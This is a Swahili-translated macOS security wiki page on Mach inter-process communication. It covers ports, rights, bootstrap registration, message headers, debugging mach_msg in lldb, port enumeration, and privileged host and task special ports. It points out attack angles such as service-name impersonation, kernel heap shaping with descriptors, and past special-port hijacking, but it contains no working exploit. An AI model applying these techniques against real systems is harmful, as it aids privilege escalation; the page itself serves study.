# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Mawasiliano Kati ya Michakato

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Utumaji wa ujumbe wa Mach kupitia Ports

### <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Mach hutumia **tasks** kama **kitengo kidogo zaidi** cha kushiriki rasilimali, na kila task inaweza kuwa na **threads nyingi**. **Tasks na threads hizi zinahusishwa kwa uwiano wa 1:1 na michakato na threads za POSIX**.

Mawasiliano kati ya tasks hufanyika kupitia Mach Inter-Process Communication (IPC), kwa kutumia njia za mawasiliano ya upande mmoja. **Ujumbe huhamishwa kati ya ports**, ambazo hufanya kazi kama **foleni za ujumbe** zinazodhibitiwa na kernel.

**Port** ni kipengele cha **msingi** cha Mach IPC. Inaweza kutumika **kutuma ujumbe na kuupokea**.

Kila mchakato una **jedwali la IPC**; humo inawezekana kupata **mach ports za mchakato huo**. Jina la mach port kwa hakika ni nambari (pointer inayoelekeza kwenye kitu cha kernel).

Mchakato unaweza pia kutuma jina la port pamoja na baadhi ya haki **kwa task nyingine**, na kernel itafanya ingizo hilo lionekane katika **jedwali la IPC la task nyingine**.

### <span class="translation-source-anchor" id="port-rights"></span>Haki za Port

Haki za port, ambazo hufafanua shughuli ambazo task inaweza kufanya, ni muhimu kwa mawasiliano haya. **Haki za port** zinazowezekana ni ([ufafanuzi kutoka hapa](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Haki ya kupokea**, ambayo huruhusu kupokea ujumbe uliotumwa kwa port. Mach ports ni foleni za MPSC (multiple-producer, single-consumer), kumaanisha kwamba katika mfumo mzima kunaweza kuwa na **haki moja tu ya kupokea kwa kila port** (tofauti na pipes, ambapo michakato mingi inaweza kuwa na file descriptors za upande wa kusoma wa pipe moja).
  - **Task yenye haki ya Kupokea** inaweza kupokea ujumbe na **kuunda haki za Kutuma**, zinazoiwezesha kutuma ujumbe. Mwanzoni, ni **task yenyewe pekee iliyo na haki ya Kupokea kwenye por**t yake.
  - Ikiwa mmiliki wa haki ya Kupokea **atakoma kufanya kazi** au ataifuta, **haki ya kutuma inakuwa isiyofaa kutumika (dead name).**
- **Haki ya kutuma**, ambayo huruhusu kutuma ujumbe kwa port.
  - Haki ya Kutuma inaweza **kunakiliwa**, hivyo task inayomiliki haki ya Kutuma inaweza kuinakili na **kuipa task ya tatu**.
  - Kumbuka kwamba **haki za port** zinaweza pia **kupitishwa** kupitia ujumbe wa Mach.
- **Haki ya kutuma mara moja**, ambayo huruhusu kutuma ujumbe mmoja kwa port kisha hutoweka.
  - Haki hii **haiwezi** **kunakiliwa**, lakini inaweza **kuhamishwa**.
- **Haki ya seti ya ports**, ambayo huwakilisha _seti ya ports_ badala ya port moja. Kuondoa ujumbe kwenye foleni ya seti ya ports huondoa ujumbe kwenye foleni ya mojawapo ya ports zilizomo. Seti za ports zinaweza kutumika kusikiliza ports kadhaa kwa wakati mmoja, kwa namna inayofanana sana na `select`/`poll`/`epoll`/`kqueue` katika Unix.
- **Dead name**, ambayo si haki halisi ya port, bali ni kishikilia nafasi tu. Port inapoharibiwa, haki zote zilizopo za port hiyo hugeuka kuwa dead names.

**Tasks zinaweza kuhamisha haki za SEND kwa wengine**, na kuwawezesha kutuma ujumbe wa kujibu. **Haki za SEND zinaweza pia kunakiliwa, hivyo task inaweza kunakili haki hiyo na kuipa task ya tatu**. Hili, likiunganishwa na mchakato wa kati unaojulikana kama **bootstrap server**, huwezesha mawasiliano yenye ufanisi kati ya tasks.

### File Ports

File ports huruhusu file descriptors kufungwa ndani ya Mach ports (kwa kutumia haki za Mach port). Inawezekana kuunda `fileport` kutoka kwa file descriptor fulani kwa kutumia `fileport_makeport` na kuunda file descriptor kutoka kwa `fileport` kwa kutumia `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Kuanzisha mawasiliano

Kama ilivyotajwa awali, inawezekana kutuma haki kwa kutumia ujumbe wa Mach; hata hivyo, **huwezi kutuma haki bila tayari kuwa na haki** ya kutuma ujumbe wa Mach. Kwa hiyo, mawasiliano ya kwanza huanzishwaje?

Kwa hili, **bootstrap server** (**launchd** kwenye mac) inahusika, kwa kuwa **kila mtu anaweza kupata haki ya SEND kwa bootstrap server**; inawezekana kuiomba haki ya kutuma ujumbe kwa mchakato mwingine:

1. Task **A** huunda **port mpya**, na kupata **haki ya RECEIVE** juu yake.
2. Task **A**, ikiwa mmiliki wa haki ya RECEIVE, **huunda haki ya SEND kwa port hiyo**.
3. Task **A** huanzisha **muunganisho** na **bootstrap server**, na **kuitumia haki ya SEND** ya port iliyounda mwanzoni.
   - Kumbuka kwamba mtu yeyote anaweza kupata haki ya SEND kwa bootstrap server.
4. Task A hutuma ujumbe wa `bootstrap_register` kwa bootstrap server ili **kuhusisha port iliyotolewa na jina** kama `com.apple.taska`
5. Task **B** huwasiliana na **bootstrap server** ili kutekeleza **utafutaji wa huduma** kwa jina (`bootstrap_lookup`). Ili bootstrap server iweze kujibu, task B itaitumia **haki ya SEND kwa port iliyounda awali** ndani ya ujumbe wa utafutaji. Ikiwa utafutaji utafanikiwa, **server hunakili haki ya SEND** iliyopokelewa kutoka kwa Task A na **kuihamishia Task B**.
   - Kumbuka kwamba mtu yeyote anaweza kupata haki ya SEND kwa bootstrap server.
6. Kwa kutumia haki hii ya SEND, **Task B** inaweza **kutuma** **ujumbe** **kwa Task A**.
7. Kwa mawasiliano ya pande mbili, kwa kawaida task **B** huunda port mpya yenye haki ya **RECEIVE** na haki ya **SEND**, na kuipa **Task A haki ya SEND** ili iweze kutuma ujumbe kwa TASK B (mawasiliano ya pande mbili).

Bootstrap server **haiwezi kuthibitisha** jina la huduma linalodaiwa na task. Hii ina maana kwamba **task** inaweza **kujiwasilisha kama task yoyote ya mfumo**, kwa mfano kwa **kudai kwa uongo jina la huduma ya uidhinishaji** na kisha kuidhinisha kila ombi.

Kwa sababu hiyo, Apple huhifadhi **majina ya huduma zinazotolewa na mfumo** katika faili salama za usanidi, zilizo katika saraka **zinazolindwa na SIP**: `/System/Library/LaunchDaemons` na `/System/Library/LaunchAgents`. Pamoja na kila jina la huduma, **binary inayohusishwa nayo huhifadhiwa pia**. Bootstrap server huunda na kushikilia **haki ya RECEIVE kwa kila mojawapo ya majina haya ya huduma**.

Kwa huduma hizi zilizofafanuliwa mapema, **mchakato wa utafutaji hutofautiana kidogo**. Jina la huduma linapotafutwa, launchd huanzisha huduma hiyo inapohitajika. Mtiririko mpya wa kazi ni kama ifuatavyo:

- Task **B** huanzisha **utafutaji** kwenye bootstrap kwa jina la huduma.
- **launchd** hukagua ikiwa task inaendelea kufanya kazi na, ikiwa haifanyi kazi, **huiwasha**.
- Task **A** (huduma) hufanya **bootstrap check-in** (`bootstrap_check_in()`). Hapa, **bootstrap** server huunda haki ya SEND, huihifadhi, na **kuhamishia Task A haki ya RECEIVE**.
- launchd hunakili **haki ya SEND na kuituma kwa Task B**.
- Task **B** huunda port mpya yenye haki ya **RECEIVE** na haki ya **SEND**, na kuipa **Task A haki ya SEND** (svc) ili iweze kutuma ujumbe kwa TASK B (mawasiliano ya pande mbili).

Hata hivyo, mchakato huu unatumika tu kwa tasks za mfumo zilizofafanuliwa mapema. Tasks zisizo za mfumo bado hufanya kazi kama ilivyoelezwa mwanzoni, jambo ambalo linaweza kuruhusu mtu kujifanya task nyingine.

> [!CAUTION]
> Kwa hiyo, launchd haipaswi kamwe kuacha kufanya kazi ghafla, la sivyo mfumo mzima utaacha kufanya kazi ghafla.

### <span class="translation-source-anchor" id="a-mach-message"></span>Ujumbe wa Mach

[Pata taarifa zaidi hapa](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Funksheni ya `mach_msg`, ambayo kimsingi ni system call, hutumiwa kutuma na kupokea ujumbe wa Mach. Funksheni hiyo inahitaji ujumbe unaotumwa uwe argument ya kwanza. Ujumbe huu lazima uanze na muundo wa `mach_msg_header_t`, ukifuatiwa na maudhui halisi ya ujumbe. Muundo huo umefafanuliwa kama ifuatavyo:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Michakato yenye _**haki ya kupokea**_ inaweza kupokea ujumbe kwenye port ya Mach. Kinyume chake, **watumaji** hupewa _**haki ya kutuma**_ au _**haki ya kutuma mara moja**_. Haki ya kutuma mara moja hutumika kutuma ujumbe mmoja pekee; baada ya hapo, huwa batili.<sup>[[11]](#references)</sup>

Sehemu ya kwanza **`msgh_bits`** ni bitmap:

- Biti ya kwanza (yenye umuhimu mkubwa zaidi) hutumika kuonyesha kuwa ujumbe ni changamano (maelezo zaidi kuhusu hili hapa chini)
- Biti ya 3 na ya 4 hutumiwa na kernel
- **Biti 5 zenye umuhimu mdogo zaidi za baiti ya 2** zinaweza kutumika kwa **voucher**: aina nyingine ya port ya kutuma jozi za ufunguo/thamani.
- **Biti 5 zenye umuhimu mdogo zaidi za baiti ya 3** zinaweza kutumika kwa **port ya ndani**
- **Biti 5 zenye umuhimu mdogo zaidi za baiti ya 4** zinaweza kutumika kwa **port ya mbali**

Aina zinazoweza kubainishwa katika port za voucher, za ndani na za mbali ni hizi (kutoka [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Kwa mfano, `MACH_MSG_TYPE_MAKE_SEND_ONCE` inaweza kutumika **kuonyesha** kwamba **haki** ya **kutuma mara moja** inapaswa kutolewa na kuhamishwa kwa port hii. Inaweza pia kubainishwa `MACH_PORT_NULL` ili kumzuia mpokeaji asiweze kujibu.

Ili kufanikisha **mawasiliano ya pande mbili** kwa urahisi, mchakato unaweza kubainisha **mach port** katika **kichwa cha ujumbe** wa mach inayoitwa _reply port_ (**`msgh_local_port`**), ambapo **mpokeaji** wa ujumbe anaweza **kutuma jibu** kwa ujumbe huu.

> [!TIP]
> Kumbuka kwamba aina hii ya mawasiliano ya pande mbili hutumika katika ujumbe wa XPC unaotarajia jibu (`xpc_connection_send_message_with_reply` na `xpc_connection_send_message_with_reply_sync`). Lakini **kwa kawaida port tofauti huundwa** kama ilivyoelezwa awali ili kuwezesha mawasiliano ya pande mbili.

Sehemu nyingine za kichwa cha ujumbe ni:

- `msgh_size`: ukubwa wa pakiti nzima.
- `msgh_remote_port`: port ambayo ujumbe huu hutumwa kupitia kwake.
- `msgh_voucher_port`: [mach vouchers](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: kitambulisho cha ujumbe huu, ambacho hutafsiriwa na mpokeaji.

> [!CAUTION]
> Kumbuka kwamba **ujumbe wa mach hutumwa kupitia `mach port`**, ambayo ni njia ya mawasiliano yenye **mpokeaji mmoja** na **watumaji wengi**, iliyojengwa ndani ya kernel ya mach. **Michakato mingi** inaweza **kutuma ujumbe** kwa mach port, lakini wakati wowote **mchakato mmoja pekee unaweza kuusoma**.

Kisha ujumbe huundwa kwa **kichwa cha `mach_msg_header_t`** kinachofuatwa na **kiwiliwili** na **sehemu ya mwisho** (ikiwa ipo), na unaweza kutoa ruhusa ya kuujibu. Katika hali hizi, kernel inahitaji tu kuhamisha ujumbe kutoka task moja hadi nyingine.

**Sehemu ya mwisho** ni **taarifa inayoongezwa kwenye ujumbe na kernel** (haiwezi kuwekwa na mtumiaji), ambayo inaweza kuombwa wakati wa kupokea ujumbe kwa kutumia flags `MACH_RCV_TRAILER_<trailer_opt>` (kuna aina tofauti za taarifa zinazoweza kuombwa).

#### <span class="translation-source-anchor" id="messages-changamano"></span><span class="translation-source-anchor" id="complex-messages"></span>Ujumbe Changamano

Hata hivyo, kuna ujumbe mwingine **changamano** zaidi, kama ule unaohamisha haki za ziada za port au kushiriki kumbukumbu, ambapo kernel pia inahitaji kutuma vitu hivi kwa mpokeaji. Katika hali hizi, biti yenye thamani kubwa zaidi ya `msgh_bits` ya kichwa huwekwa.

Descriptors zinazowezekana kuhamishwa zimefafanuliwa katika [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

Katika biti 32, descriptors zote zina ukubwa wa 12B na aina ya descriptor ipo katika byte ya 11. Katika biti 64, ukubwa hutofautiana.

> [!CAUTION]
> Kernel itanakili descriptors kutoka task moja hadi nyingine, lakini kwanza **itatengeneza nakala katika kumbukumbu ya kernel**. Mbinu hii, inayojulikana kama "Feng Shui", imetumiwa katika exploits kadhaa kuifanya **kernel inakili data katika kumbukumbu yake** kwa kusababisha mchakato ujitumie descriptors wenyewe. Kisha mchakato unaweza kupokea ujumbe huo (kernel itaufuta kutoka kumbukumbuni).
>
> Inawezekana pia **kutuma haki za port kwa mchakato wenye udhaifu**, na haki hizo za port zitaonekana tu katika mchakato huo (hata kama mchakato huo hauzishughulikii).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API za Mac Ports

Kumbuka kuwa ports zinahusishwa na namespace ya task, kwa hivyo ili kuunda au kutafuta port, namespace ya task pia huulizwa (maelezo zaidi katika `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Unda** port.
  - `mach_port_allocate` inaweza pia kuunda **port set**: haki ya kupokea kwenye kundi la ports. Kila ujumbe unapopokelewa, port ulikotoka huonyeshwa.
- `mach_port_allocate_name`: Badilisha jina la port (kwa chaguo-msingi ni integer ya biti 32)
- `mach_port_names`: Pata majina ya ports kutoka kwa target
- `mach_port_type`: Pata haki za task juu ya jina
- `mach_port_rename`: Badilisha jina la port (kama dup2 kwa FDs)
- `mach_port_allocate`: Tenga RECEIVE, PORT_SET au DEAD_NAME mpya
- `mach_port_insert_right`: Unda haki mpya katika port ambako una RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Functions zinazotumika **kutuma na kupokea ujumbe wa mach**. Toleo la overwrite huruhusu kubainisha buffer tofauti ya kupokea ujumbe (toleo lingine litaitumia tena buffer ileile).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Kutatua hitilafu za mach_msg

Kwa kuwa functions **`mach_msg`** na **`mach_msg_overwrite`** ndizo zinazotumika kutuma na kupokea ujumbe, kuweka breakpoint kwenye functions hizo kutaruhusu kukagua ujumbe uliotumwa na uliopokelewa.

Kwa mfano, anza kutatua hitilafu za application yoyote unayoweza kutatua hitilafu zake, kwa kuwa itapakia **`libSystem.B` ambayo itatumia function hii**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Ili kupata hoja za **`mach_msg`**, angalia rejista. Hizi ndizo hoja (kutoka [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Pata thamani kutoka kwenye rejista:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Kagua kichwa cha ujumbe kwa kuangalia hoja ya kwanza:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Aina hiyo ya `mach_msg_bits_t` ni ya kawaida sana ili kuruhusu jibu.

### <span class="translation-source-anchor" id="orodhesha-ports"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Orodhesha port

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**Jina** ni jina chaguo-msingi linalopewa port (angalia jinsi linavyoendelea **kuongezeka** katika byte 3 za kwanza). **`ipc-object`** ni **kitambulisho** cha kipekee cha port **kilichofichwa**.\
Pia angalia jinsi port zenye haki ya **`send`** pekee **zinavyomtambulisha mmiliki** wake (jina la port + pid).\
Pia angalia matumizi ya **`+`** kuonyesha **task nyingine zilizounganishwa kwenye port hiyo hiyo**.

Pia inawezekana kutumia [**procesxp**](https://www.newosxbook.com/tools/procexp.html) kuona pia **majina ya huduma zilizosajiliwa** (SIP ikiwa imezimwa kwa sababu ya hitaji la `com.apple.system-task-port`):

```
procesp 1 ports
```

Unaweza kusakinisha zana hii kwenye iOS kwa kuipakua kutoka [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="mfano-wa-code"></span><span class="translation-source-anchor" id="code-example"></span>Mfano wa msimbo

Kumbuka jinsi **mtumaji** **anavyotenga** port, anavyounda **haki ya kutuma** kwa jina `org.darlinghq.example` na kuituma kwa **seva ya bootstrap**, huku mtumaji akiomba **haki ya kutuma** ya jina hilo na kuitumia **kutuma ujumbe**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="ports-zenye-privilege"></span><span class="translation-source-anchor" id="privileged-ports"></span>Porti Zenye Upendeleo

Baadhi ya porti maalum huruhusu task **kutekeleza vitendo fulani nyeti au kufikia data fulani nyeti** inapokuwa na haki za **SEND** juu yake. Porti hizi zinavutia kwa mtazamo wa mshambuliaji kwa sababu ya uwezo wake na uwezekano wa **kushiriki haki za SEND kati ya task**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Porti Maalum za Host

Porti hizi huwakilishwa kwa nambari.

Haki za **SEND** zinaweza kupatikana kwa kuita **`host_get_special_port`**, na haki za **RECEIVE** kwa kuita **`host_set_special_port`**. Hata hivyo, miito yote miwili inahitaji porti ya **`host_priv`**, ambayo root pekee ndiye anayeweza kuifikia. Zaidi ya hayo, hapo awali root aliweza kuita **`host_set_special_port`** na kuteka porti yoyote, jambo lililoruhusu, kwa mfano, kukwepa saini za msimbo kwa kuteka `HOST_KEXTD_PORT` (SIP sasa huzuia hili).

Hizi zimegawanywa katika makundi 2: **Porti 7 za kwanza zinamilikiwa na kernel**; ya 1 ni `HOST_PORT`, ya 2 ni `HOST_PRIV_PORT`, ya 3 ni `HOST_IO_MASTER_PORT`, na ya 7 ni `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Zinazoanza **kutoka** nambari **8** **zinamilikiwa na daemon za mfumo** na zinaweza kupatikana zikiwa zimetangazwa katika [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Porti ya Host**: Ikiwa process ina haki ya **SEND** juu ya porti hii, inaweza kupata **taarifa** kuhusu **mfumo** kwa kuita routine zake kama vile:
  - `host_processor_info`: Pata taarifa za kichakataji
  - `host_info`: Pata taarifa za host
  - `host_virtual_physical_table_info`: Jedwali la kurasa za kumbukumbu ya virtual/physical (linahitaji MACH_VMDEBUG)
  - `host_statistics`: Pata takwimu za host
  - `mach_memory_info`: Pata mpangilio wa kumbukumbu ya kernel
- **Porti ya Host Priv**: Process yenye haki ya **SEND** juu ya porti hii inaweza kutekeleza **vitendo vyenye upendeleo** kama vile kuonyesha data ya kuwasha mfumo au kujaribu kupakia kernel extension. **Process lazima iwe root** ili kupata ruhusa hii.
  - Zaidi ya hayo, ili kuita API ya **`kext_request`**, inahitajika kuwa na entitlement nyingine za **`com.apple.private.kext*`**, ambazo hupewa programu za Apple pekee.
  - Routine nyingine zinazoweza kuitwa ni:
    - `host_get_boot_info`: Pata `machine_boot_info()`
    - `host_priv_statistics`: Pata takwimu zenye upendeleo
    - `vm_allocate_cpm`: Tenga Kumbukumbu Halisi Inayofuatana
    - `host_processors`: Tuma haki kwa vichakataji vya host
    - `mach_vm_wire`: Fanya kumbukumbu ibaki resident
  - Kwa kuwa **root** anaweza kupata ruhusa hii, anaweza kuita `host_set_[special/exception]_port[s]` ili **kuteka porti maalum za host au porti za exception**.

Inawezekana **kuona porti zote maalum za host** kwa kuendesha:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Bandari Maalumu za Task

Hizi ni bandari zilizotengwa kwa ajili ya huduma zinazojulikana sana. Inawezekana kuzipata/kuziweka kwa kuita `task_[get/set]_special_port`. Zinaweza kupatikana katika `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

